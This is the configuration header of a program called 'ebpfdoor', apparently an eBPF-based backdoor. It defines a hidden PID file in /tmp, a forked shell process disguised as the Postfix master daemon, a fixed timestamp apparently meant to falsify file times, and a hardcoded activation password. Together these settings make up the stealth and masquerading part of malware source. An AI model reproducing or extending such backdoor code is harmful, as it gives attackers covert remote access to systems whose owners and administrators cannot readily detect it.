#pragma once

// ------------------[CONFIG]---------------------

#define PROCESS_NAME "ebpfdoor"
// #define PID_PATH "/tmp/.bpf.pid"
#define FORK_PROCESS_NAME "ebpfshell"

// -----------------------------------------------

#ifndef PID_PATH
#define PID_PATH "/tmp/.door.pid"
#endif

#ifndef FILE_AM_TIME
#define FILE_AM_TIME 1225394236
#endif

#ifndef FORK_PROCESS_NAME
#define FORK_PROCESS_NAME "/usr/libexec/postfix/master"
#endif

#ifndef PASSWORD
#define PASSWORD "justforfun"
#endif

#ifndef MAX_CMD_LEN
#define MAX_CMD_LEN 1024
#endif